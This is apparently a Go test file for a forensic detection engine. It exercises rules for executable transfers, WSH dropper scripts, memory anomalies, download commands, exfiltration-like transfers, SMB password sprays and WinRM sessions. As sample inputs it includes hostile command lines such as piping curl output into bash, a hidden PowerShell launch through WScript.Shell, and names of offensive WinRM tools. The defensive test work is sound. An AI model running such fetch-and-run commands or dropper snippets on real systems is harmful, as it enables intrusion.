package detect

import (
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestWave5_PCAPMagicSchemaAndBenignHighEntropyMediaAntiFP(t *testing.T) {
	ts := time.Date(2026, 5, 1, 10, 0, 0, 0, time.UTC)
	r := netPCAPTransferredExecutableOrMasquerade{}

	// Descriptive executable magic forms from internal/pcap/objects.go must trigger.
	for _, tc := range []struct {
		name  string
		magic string
		file  string
	}{
		{"windows_exec", "Windows executable (MZ)", "stage.exe"},
		{"elf_binary", "ELF binary", "agent.bin"},
		{"macho_binary", "Mach-O binary", "helper"},
	} {
		t.Run("positive_"+tc.name, func(t *testing.T) {
			got := r.Evaluate([]model.Event{{
				ID: "exec-" + tc.name, CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventNetworkFileTransfer,
				NetworkSource: "10.0.0.10", NetworkDest: "198.51.100.40",
				Extra: map[string]string{
					"filename":       tc.file,
					"http_host":      "files.example.test",
					"magic_type":     tc.magic,
					"magic_mismatch": "false",
					"byte_size":      "40960",
					"entropy":        "6.50",
				},
			}})
			if len(got) != 1 || got[0].Severity != model.SeverityHigh {
				t.Fatalf("magic %q: got %+v, want 1 HIGH finding", tc.magic, got)
			}
		})
	}

	// Masqueraded PDF (executable disguised as PDF) must still trigger CRITICAL.
	t.Run("positive_masqueraded_pdf", func(t *testing.T) {
		got := r.Evaluate([]model.Event{{
			ID: "masq-pdf", CaseID: "c1", Timestamp: ts,
			ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventNetworkFileTransfer,
			NetworkSource: "10.0.0.10", NetworkDest: "198.51.100.40",
			Extra: map[string]string{
				"filename":       "invoice.pdf",
				"content_type":   "application/pdf",
				"magic_type":     "Windows executable (MZ)",
				"magic_mismatch": "true",
				"byte_size":      "65536",
				"entropy":        "7.80",
			},
		}})
		if len(got) != 1 || got[0].Severity != model.SeverityCritical {
			t.Fatalf("masqueraded PDF: got %+v, want 1 CRITICAL finding", got)
		}
	})

	// High-entropy unknown blob must still trigger HIGH.
	t.Run("positive_high_entropy_unknown", func(t *testing.T) {
		got := r.Evaluate([]model.Event{{
			ID: "ent-blob", CaseID: "c1", Timestamp: ts,
			ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventNetworkFileTransfer,
			NetworkSource: "10.0.0.10", NetworkDest: "198.51.100.40",
			Extra: map[string]string{
				"filename":       "data.bin",
				"http_host":      "files.example.test",
				"magic_type":     "unknown",
				"magic_mismatch": "false",
				"byte_size":      "16384",
				"entropy":        "7.92",
			},
		}})
		if len(got) != 1 || got[0].Severity != model.SeverityHigh {
			t.Fatalf("high-entropy unknown blob: got %+v, want 1 HIGH finding", got)
		}
	})

	// Benign high-entropy compressed PDF/media formats (both short and descriptive magic_type) must NOT alert.
	for _, magic := range []string{
		"pdf", "PDF document",
		"jpeg", "JPEG image",
		"jpg", "JPG image",
		"png", "PNG image",
		"gif", "GIF image",
		"webp", "WebP image",
		"ico", "ICO image",
		"woff", "woff2",
	} {
		t.Run("negative_benign_"+magic, func(t *testing.T) {
			got := r.Evaluate([]model.Event{{
				ID: "benign-" + magic, CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventNetworkFileTransfer,
				NetworkSource: "10.0.0.10", NetworkDest: "93.184.216.34",
				Extra: map[string]string{
					"filename":       "asset.dat",
					"http_host":      "cdn.example.com",
					"magic_type":     magic,
					"magic_mismatch": "false",
					"byte_size":      "65536",
					"entropy":        "7.95",
				},
			}})
			if len(got) != 0 {
				t.Fatalf("benign high-entropy %q triggered FP: %+v", magic, got)
			}
		})
	}
}

func TestWave5_HTTPPlaintextWSHDropperDetection(t *testing.T) {
	ts := time.Date(2026, 5, 1, 10, 5, 0, 0, time.UTC)
	r := networkHTTPPlaintextScriptStagingRule{}

	positives := []struct {
		name string
		ev   model.Event
	}{
		{
			name: "js_nonstd_port_activex",
			ev: model.Event{
				ID: "wsh-1", CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
				NetworkSource: "10.0.0.15", NetworkDest: "198.51.100.42", NetworkDestPort: 8080,
				Extra: map[string]string{
					"http_status":  "200",
					"http_host":    "staging.example.test:8080",
					"http_uri":     "/loader.js",
					"filename":     "loader.js",
					"content_type": "application/javascript",
					"user_agent":   "Mozilla/5.0",
					"body_preview": `var s = new ActiveXObject("WScript.Shell"); s.Run("powershell -nop -w hidden");`,
				},
			},
		},
		{
			name: "jse_bare_ip_indicators",
			ev: model.Event{
				ID: "wsh-2", CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
				NetworkSource: "10.0.0.15", NetworkDest: "198.51.100.42", NetworkDestPort: 80,
				Extra: map[string]string{
					"http_status":       "200",
					"http_host":         "198.51.100.42",
					"http_uri":          "/drop.jse",
					"filename":          "drop.jse",
					"content_type":      "text/plain",
					"script_indicators": "wscript,downloadstring",
				},
			},
		},
		{
			name: "wsf_cli_user_agent_port80",
			ev: model.Event{
				ID: "wsh-3", CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
				NetworkSource: "10.0.0.15", NetworkDest: "198.51.100.42", NetworkDestPort: 80,
				Extra: map[string]string{
					"http_status":  "200",
					"http_host":    "files.example.test",
					"http_uri":     "/task.wsf",
					"filename":     "task.wsf",
					"content_type": "application/xml",
					"user_agent":   "Microsoft-CryptoAPI/10.0 WinHTTP",
					"body_preview": `<job><script language="JScript">new ActiveXObject("WScript.Shell").Run("cmd.exe /c certutil -f http://a/b");</script></job>`,
				},
			},
		},
	}

	for _, tc := range positives {
		t.Run("positive_"+tc.name, func(t *testing.T) {
			got := r.Evaluate([]model.Event{tc.ev})
			if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
				t.Fatalf("%s: got %+v, want 1 HIGH/HIGH finding", tc.name, got)
			}
		})
	}

	negatives := []struct {
		name string
		ev   model.Event
	}{
		{
			name: "browser_web_js_port80_with_keyword",
			ev: model.Event{
				ID: "js-neg-1", CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
				NetworkSource: "10.0.0.15", NetworkDest: "93.184.216.34", NetworkDestPort: 80,
				Extra: map[string]string{
					"http_status":  "200",
					"http_host":    "cdn.example.com",
					"http_uri":     "/static/docs.js",
					"filename":     "docs.js",
					"content_type": "application/javascript",
					"user_agent":   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0",
					"body_preview": `const docSample = "Run powershell or cmd.exe in terminal";`,
				},
			},
		},
		{
			name: "benign_js_nonstd_port_no_high_risk",
			ev: model.Event{
				ID: "js-neg-2", CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
				NetworkSource: "10.0.0.15", NetworkDest: "198.51.100.42", NetworkDestPort: 8080,
				Extra: map[string]string{
					"http_status":  "200",
					"http_host":    "198.51.100.42:8080",
					"http_uri":     "/app.js",
					"filename":     "app.js",
					"content_type": "application/javascript",
					"user_agent":   "curl/8.4.0",
					"body_preview": `console.log("hello world");`,
				},
			},
		},
	}

	for _, tc := range negatives {
		t.Run("negative_"+tc.name, func(t *testing.T) {
			if got := r.Evaluate([]model.Event{tc.ev}); len(got) != 0 {
				t.Fatalf("%s triggered FP: %+v", tc.name, got)
			}
		})
	}
}

func TestWave5_MinidumpUnbackedExecDetection(t *testing.T) {
	ts := time.Date(2026, 5, 1, 11, 0, 0, 0, time.UTC)
	r := artifactMinidumpAnomalousRegion{}

	// 1. Standalone unbacked_exec (>= 4096 bytes) -> Medium/Medium.
	t.Run("unbacked_exec_only_medium", func(t *testing.T) {
		got := r.Evaluate([]model.Event{{
			ID: "ue-1", CaseID: "c1", CollectionID: "col-1", SourceFileID: "sf-1",
			Host: "WKSTN-01", Timestamp: ts, FilePath: `C:\Dumps\proc.dmp`,
			EventType: eventMinidumpMemoryRegion,
			Extra: map[string]string{
				"base_address":   "0x000001e200000000",
				"region_size":    "65536",
				"state":          "MEM_COMMIT",
				"protect":        "PAGE_EXECUTE_READ",
				"memory_type":    "MEM_PRIVATE",
				"region_anomaly": "unbacked_exec",
			},
		}})
		if len(got) != 1 {
			t.Fatalf("got %d findings, want 1", len(got))
		}
		if got[0].Severity != model.SeverityMedium || got[0].Confidence != model.ConfidenceMedium {
			t.Errorf("got sev=%s conf=%s, want medium/medium", got[0].Severity, got[0].Confidence)
		}
	})

	// 2. unbacked_exec + suspicious loaded module -> High/High.
	t.Run("unbacked_exec_with_susp_module_high", func(t *testing.T) {
		got := r.Evaluate([]model.Event{
			{
				ID: "ue-2", CaseID: "c1", CollectionID: "col-1", SourceFileID: "sf-2",
				Host: "WKSTN-01", Timestamp: ts, FilePath: `C:\Dumps\proc2.dmp`,
				EventType: eventMinidumpMemoryRegion,
				Extra: map[string]string{
					"base_address":   "0x000001e200010000",
					"region_size":    "0x10000",
					"protect":        "PAGE_EXECUTE_READ",
					"memory_type":    "MEM_PRIVATE",
					"region_anomaly": "unbacked_exec",
				},
			},
			{
				ID: "mod-2", CaseID: "c1", CollectionID: "col-1", SourceFileID: "sf-2",
				Host: "WKSTN-01", Timestamp: ts, FilePath: `C:\Dumps\proc2.dmp`,
				EventType: eventMinidumpModule,
				Extra: map[string]string{
					"module_name":     "stage.dll",
					"module_path":     `C:\Users\Public\stage.dll`,
					"suspicious_path": "true",
				},
			},
		})
		if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("got %+v, want 1 HIGH/HIGH finding", got)
		}
	})

	// 3. Negative: unbacked_exec smaller than 4096 bytes or missing region_size -> 0 findings.
	t.Run("unbacked_exec_small_or_missing_size_negative", func(t *testing.T) {
		got := r.Evaluate([]model.Event{
			{
				ID: "ue-small", CaseID: "c1", CollectionID: "col-1", SourceFileID: "sf-3",
				Host: "WKSTN-01", Timestamp: ts, FilePath: `C:\Dumps\small.dmp`,
				EventType: eventMinidumpMemoryRegion,
				Extra: map[string]string{
					"base_address":   "0x000001e200020000",
					"region_size":    "1024",
					"protect":        "PAGE_EXECUTE_READ",
					"region_anomaly": "unbacked_exec",
				},
			},
			{
				ID: "ue-nosize", CaseID: "c1", CollectionID: "col-1", SourceFileID: "sf-4",
				Host: "WKSTN-01", Timestamp: ts, FilePath: `C:\Dumps\nosize.dmp`,
				EventType: eventMinidumpMemoryRegion,
				Extra: map[string]string{
					"base_address":   "0x000001e200030000",
					"protect":        "PAGE_EXECUTE_READ",
					"region_anomaly": "unbacked_exec",
				},
			},
		})
		if len(got) != 0 {
			t.Fatalf("small/missing-size unbacked_exec triggered FP: %+v", got)
		}
	})
}

func TestWave5_MemoryDownloadCommandRequiresTargetForCurlAndWget(t *testing.T) {
	positives := []string{
		`curl -O http://198.51.100.7/payload.bin`,
		`curl.exe -fsSL https://downloads.example.com/script.ps1`,
		`curl -O 198.51.100.7:8080/agent`,
		`curl -sSL staging.example.org/stage.sh | bash`,
		`wget -q ftp://198.51.100.7/tool.tar.gz`,
		`wget -O /tmp/out.sh https://files.example.net/run.sh`,
	}
	for _, cmd := range positives {
		ev := memoryNativeEvent("dl-pos", testEvtMemoryCommandFragment, memoryNativeScannerExtra())
		ev.CommandLine = cmd
		if got := findingsFor("memory-download-command", []model.Event{ev}); len(got) != 1 {
			t.Errorf("positive %q: got %d findings, want 1", cmd, len(got))
		}
	}

	negatives := []string{
		`curl -O`,
		`curl -sSL -O`,
		`curl --help`,
		`curl -o C:\Windows\Temp\out.exe`,
		`curl.exe -O payload.exe`,
		`curl -O; echo example.com`,
		`Usage: curl -O [options...] <url>`,
		`wget -q -O /tmp/out.sh`,
		`wget --version`,
	}
	for _, cmd := range negatives {
		ev := memoryNativeEvent("dl-neg", testEvtMemoryCommandFragment, memoryNativeScannerExtra())
		ev.CommandLine = cmd
		if got := findingsFor("memory-download-command", []model.Event{ev}); len(got) != 0 {
			t.Errorf("negative %q triggered FP: %+v", cmd, got)
		}
	}
}

func TestWave5_InternalBulkOneWayRawTCPStagingExfil(t *testing.T) {
	r := networkDataExfiltrationAsymmetryRule{}

	// Positive 1: 67.9 MiB outbound, 0 bytes return to internal host on :8080 -> High/High.
	t.Run("positive_internal_raw_tcp_zero_return", func(t *testing.T) {
		got := r.Evaluate([]model.Event{{
			ID: "int-1", CaseID: "c1", EventType: model.EventNetworkConnection,
			NetworkSource: "10.10.1.5", NetworkDest: "10.10.1.50", NetworkDestPort: 8080,
			Extra: map[string]string{
				"bytes_to_server": "71198310", // ~67.9 MiB
				"bytes_to_client": "0",
			},
		}})
		if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("got %+v, want 1 HIGH/HIGH finding", got)
		}
	})

	// Positive 2: 25 MiB outbound, < 1% return to internal host on :9001 -> Medium/Medium.
	t.Run("positive_internal_raw_tcp_sub_1pct_medium", func(t *testing.T) {
		got := r.Evaluate([]model.Event{{
			ID: "int-2", CaseID: "c1", EventType: model.EventNetworkConnection,
			NetworkSource: "192.168.10.4", NetworkDest: "192.168.10.99", NetworkDestPort: 9001,
			Extra: map[string]string{
				"bytes_to_server": "26214400", // 25 MiB
				"bytes_to_client": "102400",   // 100 KiB (< 1%)
			},
		}})
		if len(got) != 1 || got[0].Severity != model.SeverityMedium || got[0].Confidence != model.ConfidenceMedium {
			t.Fatalf("got %+v, want 1 MEDIUM/MEDIUM finding", got)
		}
	})

	// Negatives: excluded storage/DB/SSH/HTTPS ports, loopback, >= 1% return, or < 20 MiB.
	excludedPorts := []int{445, 139, 2049, 3260, 1433, 3306, 5432, 9200, 22, 443}
	for _, p := range excludedPorts {
		got := r.Evaluate([]model.Event{{
			ID: "int-excl", CaseID: "c1", EventType: model.EventNetworkConnection,
			NetworkSource: "10.10.1.5", NetworkDest: "10.10.1.50", NetworkDestPort: p,
			Extra: map[string]string{
				"bytes_to_server": "104857600",
				"bytes_to_client": "0",
			},
		}})
		if len(got) != 0 {
			t.Errorf("internal excluded port %d triggered FP: %+v", p, got)
		}
	}

	negEvents := []struct {
		name string
		ev   model.Event
	}{
		{
			name: "loopback",
			ev: model.Event{
				ID: "neg-lo", CaseID: "c1", EventType: model.EventNetworkConnection,
				NetworkSource: "127.0.0.1", NetworkDest: "127.0.0.1", NetworkDestPort: 8080,
				Extra: map[string]string{"bytes_to_server": "71198310", "bytes_to_client": "0"},
			},
		},
		{
			name: "return_above_1pct",
			ev: model.Event{
				ID: "neg-ret", CaseID: "c1", EventType: model.EventNetworkConnection,
				NetworkSource: "10.10.1.5", NetworkDest: "10.10.1.50", NetworkDestPort: 8080,
				Extra: map[string]string{"bytes_to_server": "26214400", "bytes_to_client": "524288"}, // 2%
			},
		},
		{
			name: "below_20mib",
			ev: model.Event{
				ID: "neg-small", CaseID: "c1", EventType: model.EventNetworkConnection,
				NetworkSource: "10.10.1.5", NetworkDest: "10.10.1.50", NetworkDestPort: 8080,
				Extra: map[string]string{"bytes_to_server": "15728640", "bytes_to_client": "0"}, // 15 MiB
			},
		},
	}
	for _, tc := range negEvents {
		if got := r.Evaluate([]model.Event{tc.ev}); len(got) != 0 {
			t.Errorf("negative %s triggered FP: %+v", tc.name, got)
		}
	}
}

func TestWave5_NetworkSMBPasswordSpray(t *testing.T) {
	base := time.Date(2026, 5, 1, 12, 0, 0, 0, time.UTC)
	r := networkSMBPasswordSprayRule{}

	mkSMB := func(id string, offSec int, src, dst, user, ntstatus, statusName string) model.Event {
		return model.Event{
			ID: id, CaseID: "c1", Timestamp: base.Add(time.Duration(offSec) * time.Second),
			ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventNetworkConnection,
			NetworkSource: src, NetworkDest: dst, NetworkDestPort: 445,
			User: user,
			Extra: map[string]string{
				"smb_command":     "SESSION_SETUP",
				"smb_ntstatus":    ntstatus,
				"smb_status_name": statusName,
			},
		}
	}

	// 1. Base: 5 failures -> Medium/Medium.
	t.Run("positive_5_failures_medium", func(t *testing.T) {
		var evs []model.Event
		for i := 0; i < 5; i++ {
			evs = append(evs, mkSMB("f"+itoa(i), i, "10.0.1.50", "10.0.1.10", "user"+itoa(i), "0xc000006d", "STATUS_LOGON_FAILURE"))
		}
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityMedium || got[0].Confidence != model.ConfidenceMedium {
			t.Fatalf("got %+v, want 1 MEDIUM/MEDIUM finding", got)
		}
	})

	// 2. 3 distinct accounts failed -> triggers Medium/Medium.
	t.Run("positive_3_distinct_accounts_medium", func(t *testing.T) {
		evs := []model.Event{
			mkSMB("u1", 1, "10.0.1.51", "10.0.1.10", "alice", "0xc000006d", "STATUS_LOGON_FAILURE"),
			mkSMB("u2", 2, "10.0.1.51", "10.0.1.10", "bob", "0xc0000022", "STATUS_ACCESS_DENIED"),
			mkSMB("u3", 3, "10.0.1.51", "10.0.1.10", "charlie", "0xc0000234", "STATUS_ACCOUNT_LOCKED_OUT"),
		}
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityMedium {
			t.Fatalf("got %+v, want 1 MEDIUM finding", got)
		}
	})

	// 3. Escalated High/High: 5 failures followed by STATUS_SUCCESS.
	t.Run("positive_failures_then_success_high", func(t *testing.T) {
		var evs []model.Event
		for i := 0; i < 5; i++ {
			evs = append(evs, mkSMB("h"+itoa(i), i, "10.0.1.52", "10.0.1.10", "acct"+itoa(i), "0xc000006d", "STATUS_LOGON_FAILURE"))
		}
		evs = append(evs, mkSMB("hsuc", 10, "10.0.1.52", "10.0.1.10", "svc_backup", "0x00000000", "STATUS_SUCCESS"))
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("got %+v, want 1 HIGH/HIGH finding", got)
		}
	})

	// 4. Escalated Critical/High: >= 10 failures across multiple hosts followed by STATUS_SUCCESS.
	t.Run("positive_10_failures_multi_host_then_success_critical", func(t *testing.T) {
		var evs []model.Event
		for i := 0; i < 10; i++ {
			dst := "10.0.1.10"
			if i%2 == 1 {
				dst = "10.0.1.11"
			}
			evs = append(evs, mkSMB("c"+itoa(i), i, "10.0.1.53", dst, "emp"+itoa(i), "0xc000006d", "STATUS_LOGON_FAILURE"))
		}
		evs = append(evs, mkSMB("csuc", 20, "10.0.1.53", "10.0.1.11", "admin_ops", "0x00000000", "STATUS_SUCCESS"))
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityCritical || got[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("got %+v, want 1 CRITICAL/HIGH finding", got)
		}
	})

	// 5. Prior STATUS_SUCCESS before failures must NOT falsely escalate.
	t.Run("prior_success_before_failures_stays_medium", func(t *testing.T) {
		evs := []model.Event{
			mkSMB("pre-ok", 0, "10.0.1.54", "10.0.1.10", "alice", "0x00000000", "STATUS_SUCCESS"),
			mkSMB("p1", 10, "10.0.1.54", "10.0.1.10", "bob", "0xc000006d", "STATUS_LOGON_FAILURE"),
			mkSMB("p2", 11, "10.0.1.54", "10.0.1.10", "carol", "0xc000006d", "STATUS_LOGON_FAILURE"),
			mkSMB("p3", 12, "10.0.1.54", "10.0.1.10", "dave", "0xc000006d", "STATUS_LOGON_FAILURE"),
		}
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityMedium {
			t.Fatalf("got %+v, want 1 MEDIUM finding (no false escalation from earlier success)", got)
		}
	})

	// 6. Negatives: < 5 failures with < 3 accounts/hosts, NTLM challenges, non-SESSION_SETUP commands.
	t.Run("negative_low_count_and_challenges", func(t *testing.T) {
		evs := []model.Event{
			mkSMB("n1", 1, "10.0.1.60", "10.0.1.10", "alice", "0xc000006d", "STATUS_LOGON_FAILURE"),
			mkSMB("n2", 2, "10.0.1.60", "10.0.1.10", "alice", "0xc000006d", "STATUS_LOGON_FAILURE"),
			mkSMB("n3", 3, "10.0.1.60", "10.0.1.10", "alice", "0xc0000016", "STATUS_MORE_PROCESSING_REQUIRED"),
			mkSMB("n4", 4, "10.0.1.60", "10.0.1.10", "alice", "0xc0000016", "STATUS_MORE_PROCESSING_REQUIRED"),
			mkSMB("n5", 5, "10.0.1.60", "10.0.1.10", "alice", "0xc0000016", "STATUS_MORE_PROCESSING_REQUIRED"),
			{
				ID: "n-tree", CaseID: "c1", Timestamp: base.Add(6 * time.Second),
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventNetworkConnection,
				NetworkSource: "10.0.1.60", NetworkDest: "10.0.1.10", NetworkDestPort: 445,
				Extra: map[string]string{
					"smb_command":     "TREE_CONNECT",
					"smb_ntstatus":    "0xc0000022",
					"smb_status_name": "STATUS_ACCESS_DENIED",
				},
			},
		}
		if got := r.Evaluate(evs); len(got) != 0 {
			t.Fatalf("benign low-count/challenge SMB events triggered FP: %+v", got)
		}
	})
}

func TestWave5_NetworkWinRMRemoteSession(t *testing.T) {
	ts := time.Date(2026, 5, 1, 13, 0, 0, 0, time.UTC)
	r := networkWinRMRemoteSessionRule{}

	// 1. Base: standard WinRM session on 5985/wsman with non-privileged user -> Medium/Medium.
	t.Run("positive_base_medium", func(t *testing.T) {
		got := r.Evaluate([]model.Event{{
			ID: "w1", CaseID: "c1", Timestamp: ts,
			ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
			NetworkSource: "10.0.2.5", NetworkDest: "10.0.2.20", NetworkDestPort: 5985,
			Extra: map[string]string{
				"http_uri":   "/wsman",
				"user_agent": "Microsoft WinRM Client",
				"ntlm_user":  "jsmith",
			},
		}})
		if len(got) != 1 || got[0].Severity != model.SeverityMedium || got[0].Confidence != model.ConfidenceMedium {
			t.Fatalf("got %+v, want 1 MEDIUM/MEDIUM finding", got)
		}
	})

	// 2. Escalated: non-native offensive/scripting WinRM client UA -> High/High.
	for _, ua := range []string{"Ruby WinRM Client", "evil-winrm/3.5", "python-winrm/0.4", "pywinrm", "go-winrm/1.0"} {
		t.Run("positive_offensive_ua_"+ua, func(t *testing.T) {
			got := r.Evaluate([]model.Event{{
				ID: "w-ua", CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
				NetworkSource: "10.0.2.5", NetworkDest: "10.0.2.20", NetworkDestPort: 5986,
				Extra: map[string]string{
					"http_uri":   "/WSMAN",
					"user_agent": ua,
				},
			}})
			if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
				t.Fatalf("UA %q: got %+v, want 1 HIGH/HIGH finding", ua, got)
			}
		})
	}

	// 3. Escalated: privileged NTLM account over plaintext HTTP :5985 -> High/High.
	t.Run("positive_privileged_plaintext_5985_high", func(t *testing.T) {
		got := r.Evaluate([]model.Event{{
			ID: "w-priv", CaseID: "c1", Timestamp: ts,
			ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
			NetworkSource: "10.0.2.5", NetworkDest: "10.0.2.20", NetworkDestPort: 5985,
			Extra: map[string]string{
				"http_uri":    "/wsman",
				"user_agent":  "Microsoft WinRM Client",
				"ntlm_user":   `CORP\Administrator`,
				"ntlm_domain": "CORP",
			},
		}})
		if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("got %+v, want 1 HIGH/HIGH finding", got)
		}
	})

	// 4. Privileged user over HTTPS :5986 with native client stays Medium/Medium (not plaintext :5985).
	t.Run("positive_privileged_https_5986_medium", func(t *testing.T) {
		got := r.Evaluate([]model.Event{{
			ID: "w-tls", CaseID: "c1", Timestamp: ts,
			ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
			NetworkSource: "10.0.2.5", NetworkDest: "10.0.2.20", NetworkDestPort: 5986,
			Extra: map[string]string{
				"http_uri":   "/wsman",
				"user_agent": "Microsoft WinRM Client",
				"ntlm_user":  "Administrator",
			},
		}})
		if len(got) != 1 || got[0].Severity != model.SeverityMedium || got[0].Confidence != model.ConfidenceMedium {
			t.Fatalf("got %+v, want 1 MEDIUM/MEDIUM finding", got)
		}
	})

	// 5. Negatives: non-WinRM port or non-/wsman URI -> 0 findings.
	t.Run("negative_non_winrm_port_or_uri", func(t *testing.T) {
		evs := []model.Event{
			{
				ID: "wn-1", CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
				NetworkSource: "10.0.2.5", NetworkDest: "10.0.2.20", NetworkDestPort: 80,
				Extra: map[string]string{"http_uri": "/wsman"},
			},
			{
				ID: "wn-2", CaseID: "c1", Timestamp: ts,
				ArtifactType: model.ArtifactNetworkCapture, EventType: model.EventWebRequest,
				NetworkSource: "10.0.2.5", NetworkDest: "10.0.2.20", NetworkDestPort: 5985,
				Extra: map[string]string{"http_uri": "/healthz"},
			},
		}
		if got := r.Evaluate(evs); len(got) != 0 {
			t.Fatalf("non-WinRM traffic triggered FP: %+v", got)
		}
	})
}
